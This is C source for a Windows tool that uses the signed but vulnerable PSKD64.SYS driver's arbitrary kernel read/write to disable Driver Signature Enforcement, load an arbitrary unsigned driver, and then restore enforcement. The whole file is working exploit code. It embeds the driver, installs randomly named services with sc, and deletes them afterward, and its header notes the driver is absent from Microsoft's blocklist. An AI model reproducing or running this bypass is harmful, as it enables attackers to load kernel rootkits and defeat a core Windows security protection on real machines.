// DseLoaderP - DSE bypass via PSKD64.SYS (APSoft PCIScope) arbitrary kernel R/W.
// PSKD64.SYS is EV-signed (SSL.com), not on the Microsoft vulnerable driver blocklist
// on the 26300 test VM (VulnerableDriverBlocklistEnable=1) and loads with it on.
//
//   DseLoaderP.exe --svc <service-name>              start an existing service
//   DseLoaderP.exe <driver.sys> [type]               create+start a target driver service
//   ... --pskd <PSKD64.SYS>                          use this file instead of the embedded one
//
// The PSKD64 driver is embedded as resource 101 (pskd64.rc). Requires Administrator
// and, on the first run, internet access to fetch ntoskrnl.pdb.

#include <windows.h>
#include <shlobj.h>
#include <stdio.h>
#include <stdlib.h>

#include "pskd_backend.hpp"

#define CorOpenDevice  PskdOpenDevice
#define CorCloseDevice PskdCloseDevice
#define CorRead64      PskdRead64
#define CorWrite64     PskdWrite64

#include "DseTool.hpp"

#define PSKD_RES 101

static INT RunCmd(CONST CHAR* fmt, ...) {
    CHAR cmd[MAX_PATH * 2 + 64];
    va_list args;
    va_start(args, fmt);
    vsprintf_s(cmd, sizeof(cmd), fmt, args);
    va_end(args);
    printf("> %s\n", cmd);
    return system(cmd);
}

// writes the embedded PSKD64.SYS to %TEMP%, returns TRUE on success
static BOOL WriteEmbeddedPskd(CHAR* out, DWORD cch) {
    HRSRC r = FindResourceA(NULL, MAKEINTRESOURCEA(PSKD_RES), (LPCSTR)RT_RCDATA);
    if (!r) return FALSE;
    DWORD sz = SizeofResource(NULL, r);
    HGLOBAL g = LoadResource(NULL, r);
    if (!g || !sz) return FALSE;
    const BYTE* p = (const BYTE*)LockResource(g);
    if (!p) return FALSE;
    CHAR tmp[MAX_PATH];
    if (!GetTempPathA(MAX_PATH, tmp)) return FALSE;
    sprintf_s(out, cch, "%s%X%llX.sys", tmp, GetCurrentProcessId(), GetTickCount64());
    HANDLE h = CreateFileA(out, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) return FALSE;
    DWORD w = 0;
    BOOL ok = WriteFile(h, p, sz, &w, NULL) && w == sz;
    CloseHandle(h);
    return ok;
}

static VOID Usage(CONST CHAR* exe) {
    printf("usage: %s --svc <service-name>\n", exe);
    printf("       %s <driver.sys> [type= kernel|filesys]\n", exe);
    printf("       (option --pskd <PSKD64.SYS> overrides the embedded driver)\n");
}

INT main(INT argc, CHAR* argv[]) {
    if (argc < 2) { Usage(argv[0]); return 1; }
    if (!IsUserAnAdmin()) {
        printf("[-] administrator rights required\n");
        return 1;
    }

    BOOL svcMode = FALSE;
    CHAR svcTarget[64] = { 0 };
    CONST CHAR* svcType = "kernel";
    CHAR drvPath[MAX_PATH] = { 0 };
    CHAR pskdPath[MAX_PATH] = { 0 };
    CHAR pskdTmp[MAX_PATH] = { 0 };

    INT i = 1;
    if (i < argc && strcmp(argv[i], "--pskd") == 0) {
        if (i + 1 >= argc || !argv[i + 1][0]) { Usage(argv[0]); return 1; }
        if (!GetFullPathNameA(argv[i + 1], MAX_PATH, pskdPath, NULL)) { Usage(argv[0]); return 1; }
        i += 2;
    }
    if (i >= argc) { Usage(argv[0]); return 1; }

    if (strcmp(argv[i], "--svc") == 0) {
        if (i + 1 >= argc || !argv[i + 1][0]) { printf("[-] --svc needs a service name\n"); return 1; }
        svcMode = TRUE;
        lstrcpynA(svcTarget, argv[i + 1], sizeof(svcTarget));
        printf("[*] target service: %s\n", svcTarget);
    } else {
        DWORD n = GetFullPathNameA(argv[i], MAX_PATH, drvPath, NULL);
        if (!n || n >= MAX_PATH) { printf("[-] invalid driver path\n"); return 1; }
        if (i + 1 < argc && argv[i + 1][0]) svcType = argv[i + 1];
        printf("[*] target driver: %s (type=%s)\n", drvPath, svcType);
    }

    BOOL failed = FALSE;
    if (!pskdPath[0]) {
        if (!WriteEmbeddedPskd(pskdTmp, MAX_PATH)) {
            printf("[-] cannot write embedded PSKD64\n");
            return 1;
        }
        lstrcpynA(pskdPath, pskdTmp, MAX_PATH);
        printf("[*] embedded PSKD64 -> %s\n", pskdPath);
    }

    CHAR pskdSvc[32];
    sprintf_s(pskdSvc, sizeof(pskdSvc), "p%X%llX", GetCurrentProcessId(), GetTickCount64());
    CHAR drvSvc[32];
    HANDLE hDev = INVALID_HANDLE_VALUE;
    BOOL pskdCreated = FALSE, pskdStarted = FALSE, dseDisabled = FALSE, drvCreated = FALSE;

    printf("[*] installing PSKD64 service: %s\n", pskdSvc);
    if (RunCmd("sc create %s type= kernel binPath= \"\\??\\%s\"", pskdSvc, pskdPath) != 0) {
        printf("[-] sc create (PSKD64) failed\n");
        failed = TRUE;
        goto cleanup;
    }
    pskdCreated = TRUE;
    if (RunCmd("sc start %s", pskdSvc) != 0) {
        printf("[-] sc start (PSKD64) failed\n");
        failed = TRUE;
        goto cleanup;
    }
    pskdStarted = TRUE;
    printf("[+] PSKD64 started\n");

    if (!CorOpenDevice(&hDev)) {
        printf("[-] cannot open PSKD64 device\n");
        failed = TRUE;
        goto cleanup;
    }
    printf("[+] PSKD64 device opened\n");

    printf("[*] disabling DSE\n");
    if (!DisableDSE(hDev)) {
        printf("[-] DisableDSE failed\n");
        failed = TRUE;
        goto cleanup;
    }
    dseDisabled = TRUE;
    printf("[+] DSE disabled\n");

    if (svcMode) {
        INT rc = RunCmd("sc start %s", svcTarget);
        if (rc != 0) {
            printf("[-] sc start %s failed (rc=%d)\n", svcTarget, rc);
            failed = TRUE;
        } else {
            printf("[+] service %s started\n", svcTarget);
        }
    } else {
        sprintf_s(drvSvc, sizeof(drvSvc), "r%X%llX", GetCurrentProcessId(), GetTickCount64());
        printf("[*] installing target driver service: %s\n", drvSvc);
        if (RunCmd("sc create %s type= %s binPath= \"\\??\\%s\"", drvSvc, svcType, drvPath) != 0) {
            printf("[-] sc create (target) failed\n");
            failed = TRUE;
            goto cleanup;
        }
        drvCreated = TRUE;
        INT rc = RunCmd("sc start %s", drvSvc);
        RunCmd("sc delete %s", drvSvc);
        drvCreated = FALSE;
        if (rc != 0) {
            printf("[-] sc start (target) failed (rc=%d)\n", rc);
            failed = TRUE;
        } else {
            printf("[+] target driver loaded\n");
        }
    }

cleanup:
    if (drvCreated) RunCmd("sc delete %s", drvSvc);
    if (dseDisabled) {
        printf("[*] restoring DSE\n");
        if (RestoreDSE(hDev)) printf("[+] DSE restored\n");
        else { printf("[-] RestoreDSE failed\n"); failed = TRUE; }
    }
    if (hDev != INVALID_HANDLE_VALUE) CorCloseDevice(&hDev);
    if (pskdStarted) RunCmd("sc stop %s", pskdSvc);
    if (pskdCreated) RunCmd("sc delete %s", pskdSvc);
    if (pskdTmp[0]) DeleteFileA(pskdTmp);

    if (!failed) printf("[+] done\n");
    return failed ? 1 : 0;
}
